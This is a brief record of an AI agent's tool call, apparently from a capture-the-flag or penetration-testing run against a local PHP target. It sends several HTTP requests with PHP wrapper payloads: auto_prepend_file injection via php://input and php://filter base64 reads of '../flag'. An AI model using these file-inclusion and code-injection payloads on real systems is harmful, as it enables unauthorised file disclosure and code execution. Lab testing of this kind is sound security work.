# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 测试multipart中php_value注入与open_basedir是否存在","directly_call_identifier":"php_value_multipart_openbasedir_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32798","concurrent":3,"delay-seconds":0,"https":"auto","max-body-size":2048,"method":"GET","paths":["/post.php?id=EternalBlue\u0026php_value=auto_prepend_file=php://input","/post.php?id=php://filter/convert.base64-encode/resource=../flag","/post.php?id=compress.zlib://php://filter/read=convert.base64-encode/resource=EternalBlue"],"timeout":10}}
```

